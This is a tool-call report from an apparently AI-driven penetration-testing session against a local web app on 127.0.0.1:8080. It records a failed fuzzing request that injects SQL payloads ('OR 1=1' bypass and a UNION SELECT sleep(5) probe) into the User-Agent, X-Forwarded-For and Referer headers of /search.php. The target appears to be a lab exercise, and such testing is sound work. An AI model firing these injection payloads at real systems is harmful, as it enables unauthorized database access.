# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MsH7edaoX4r6tti4c73ZZS1RPU
- **Identifier**: search_header_sqli2

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 3
method: GET
packet: "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: {{params(p)}}\r\nX-Forwarded-For: {{params(p)}}\r\nReferer: {{params(p)}}\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nusername=x"
query: {}
redirect-times: 3
runtime_id: bc64f571-ca6c-47a2-9742-963918c6c74e
timeout: 10
variables:
    p:
        - normal-test
        - x'/**/OR/**/1=1#
        - x'/**/union/**/select/**/sleep(5)#
``````````

## Execution Result Preview

``````````
OBSERVATIONS:
exec yakc with code failed: Panic Stack:
__yak_main__
483 |     if fuzztag {
 484 |         packets, renderErr = fuzz.RenderHTTPTemplate(packet, variables, maxRequests, requestCtx)
 485 |         if renderErr != nil {
 486 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 487 |         }
 488 |     }
 489 |     for _, renderedPacket := range packets {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 3. max-requests=3; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.[error] exec yakc with code failed: Panic Stack:
__yak_main__
483 |     if fuzztag {
 484 |         packets, renderErr = fuzz.RenderHTTPTemplate(packet, variables, maxRequests, requestCtx)
 485 |         if renderErr != nil {
 486 >             die(formatFuzzTagRenderFailure(renderErr))
                      ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
 487 |         }
 488 |     }
 489 |     for _, renderedPacket := range packets {

YakVM Panic: FuzzTag render failed before sending: template expansion exceeds request limit 3. max-requests=3; no request was sent. Recovery: reduce the FuzzTag combinations or increase max-requests (allowed range 1..500), then retry.


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/25_do_http_request_search_header_sqli2/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/25_do_http_request_search_header_sqli2/result.txt
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/25_do_http_request_search_header_sqli2/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/25_do_http_request_search_header_sqli2/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/25_do_http_request_search_header_sqli2/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/25_do_http_request_search_header_sqli2/result.txt)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/25_do_http_request_search_header_sqli2/manifest.json)
